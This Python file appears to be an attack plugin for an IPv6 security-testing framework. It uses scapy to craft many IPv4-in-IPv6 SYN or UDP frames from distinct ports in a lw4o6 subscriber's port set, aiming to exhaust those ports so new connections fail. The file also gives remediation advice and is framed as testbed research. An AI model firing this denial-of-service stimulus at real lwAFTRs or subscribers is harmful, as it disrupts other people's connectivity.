"""lw4o6 subscriber source-port exhaustion (RFC 7596 Sec 5.1 / Sec 9).

lw4o6 (RFC 7596) is a Lightweight 4-over-6 softwire: the lwB4 (customer) does NAPT44
locally, then encapsulates IPv4-in-IPv6 (4in6, outer Next-Header 4) to the lwAFTR, which is
stateless and only validates each packet against a per-subscriber binding - the subscriber's
IPv6 binding prefix, its shared IPv4 address, and its SINGLE Port-Set ID (RFC 7596 Sec 5.1:
one PSID per lwB4, no way to request more; Sec 6.2: lwAFTR validates source IPv6 + IPv4 +
port against the binding table).

Because the subscriber owns only ONE restricted port set, the pool of usable source ports is
small and fixed. RFC 7596 Sec 9 names this as a weakness ("the port set is smaller ... making
it easier to guess"). This is the single attack the prior-art security line actually ran live:
Al-Azzawi & Lencse (Computer Journal 2025, Sec 6) exhausted a lw4o6 subscriber's source ports
in under a second with dns64perf++ on a Jool/TAYGA testbed - the benchmark ptjanus6 should be
able to reproduce and measure.

This module builds the exhaustion STIMULUS: many distinct 4in6 flows from the lwB4's binding
to the lwAFTR, each consuming a different source port drawn from the subscriber's own PSID
port set (RFC 7597 App. B layout), so collectively they fill the restricted set and a fresh
connection has no port left.

Offline oracle (tests/test_lw4o6_port_exhaust.py) decides the structural property with no live
target: the outer is a 4in6 softwire to the lwAFTR, the inner IPv4 source is the bound IPv4,
and every inner source port lies inside the subscriber's single PSID set and they are
distinct. Whether the lwAFTR/lwB4 actually runs out of ports and denies a new connection is a
live CONSEQUENCE - the exact thing to measure on the testbed. Efficacy therefore stays
evidence_ceiling=not-provable-here until that measurement exists; this module does NOT claim
a successful exhaustion.
"""
from __future__ import annotations

from scapy.layers.inet import IP, TCP, UDP
from scapy.layers.inet6 import IPv6
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class Lw4o6PortExhaust(AttackPlugin):
    id = "lw4o6-port-exhaust"
    name = "lw4o6 subscriber source-port exhaustion"
    category = "lw4o6"
    aliases = ("lw4o6-exhaust", "lwaftr-port-exhaust")
    description = (
        "Open many 4in6 flows from an lwB4 binding to the lwAFTR, each using a distinct "
        "source port from the subscriber's single PSID port set (RFC 7596 Sec 5.1), to fill "
        "the restricted set so no port is left for a new connection."
    )
    survey_ref = "6.2"
    rfc_refs = ("RFC 7596 Sec 5.1", "RFC 7596 Sec 6.2", "RFC 7596 Sec 9",
                "RFC 7597 App. B", "RFC 6888")
    efficacy = (
        "Denies new connections only where the subscriber's port set is genuinely small and "
        "the lwB4/lwAFTR enforce the single-PSID binding (RFC 7596 Sec 5.1); a deployment with "
        "a large port set or multiple PSIDs resists it. Exhaustion is a live consequence."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("aftr", "lwAFTR IPv6 address (softwire destination)",
                         default="2001:db8:a::1"),
            PluginOption("b4", "lwB4 binding IPv6 source (the subscriber's binding prefix addr)",
                         default="2001:db8:b4::2"),
            PluginOption("ce-v4", "the subscriber's bound (shared) IPv4 address",
                         default="198.51.100.5"),
            PluginOption("psid", "the subscriber's single Port-Set ID", default=5, type=int),
            PluginOption("psid-len", "PSID length in bits (k); the set holds 2^(16-A-k) ports "
                         "per range", default=8, type=int),
            PluginOption("psid-offset", "PSID offset A (RFC 7597 App. B)", default=6, type=int),
            PluginOption("inner-dst", "inner IPv4 destination the flows target",
                         default="203.0.113.1"),
            PluginOption("dport", "inner destination port", default=80, type=int),
            PluginOption("num", "distinct source ports (flows) to open from the PSID set",
                         default=64, type=int),
            PluginOption("proto", "inner transport", default="tcp-syn",
                         choices=["tcp-syn", "udp"]),
            PluginOption("aftr-mac", "explicit lwAFTR/next-hop MAC (skips ND)", default=None),
        ]

    def _psid_ports(self, psid: int, plen: int, off: int, want: int) -> list[int]:
        """Distinct ports that all belong to the subscriber's PSID set (RFC 7597 App. B).

        Walk the range index i (>=1, skipping the well-known range) and the in-range offset
        j; map_psid_port raises when i overruns the offset field, so stop there."""
        ports: list[int] = []
        seen: set[int] = set()
        m = max(0, 16 - off - plen)              # in-range width (number of j values per range)
        i = 1
        while len(ports) < want:
            try:
                wire.map_psid_port(psid, plen, off, i=i, j=0)   # probe: does range i exist?
            except ValueError:
                break  # no more port ranges available for this PSID
            for j in range(1 << m):
                p = wire.map_psid_port(psid, plen, off, i=i, j=j)
                if p not in seen:
                    seen.add(p)
                    ports.append(p)
                    if len(ports) >= want:
                        break
            i += 1
        return ports

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        aftr = ctx.opt("aftr", "2001:db8:a::1")
        b4 = ctx.opt("b4", "2001:db8:b4::2")
        isrc = ctx.opt("ce-v4", "198.51.100.5")
        idst = ctx.opt("inner-dst", "203.0.113.1")
        dport = int(ctx.opt("dport", 80))
        psid = int(ctx.opt("psid", 5))
        plen = int(ctx.opt("psid-len", 8))
        off = int(ctx.opt("psid-offset", 6))
        want = max(1, int(ctx.opt("num", 64)))
        proto = ctx.opt("proto", "tcp-syn")

        ports = self._psid_ports(psid, plen, off, want)
        nmac = wire.peer_mac(aftr, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("aftr-mac"))
        eth = wire.ether_for(aftr, src_mac, nmac)
        frames = []
        for sport in ports:
            if proto == "udp":
                inner = IP(src=isrc, dst=idst) / UDP(sport=sport, dport=dport) / Raw(b"\x00" * 8)
            else:
                inner = IP(src=isrc, dst=idst) / TCP(sport=sport, dport=dport, flags="S")
            # IPv6 / IPv4 => outer Next Header 4 (the lw4o6 softwire encapsulation).
            frames.append(eth / IPv6(src=b4, dst=aftr) / inner)
        return frames

    def remediation(self) -> str:
        return (
            "Provision a larger port set (smaller PSID length) or multiple PSIDs per "
            "subscriber where supported, and rate-limit per-binding new-flow creation at the "
            "lwAFTR (RFC 6888 CGN limits). Monitor per-subscriber port-set occupancy and alert "
            "on sustained saturation; honour PMTUD to avoid fragmentation amplifying the load."
        )
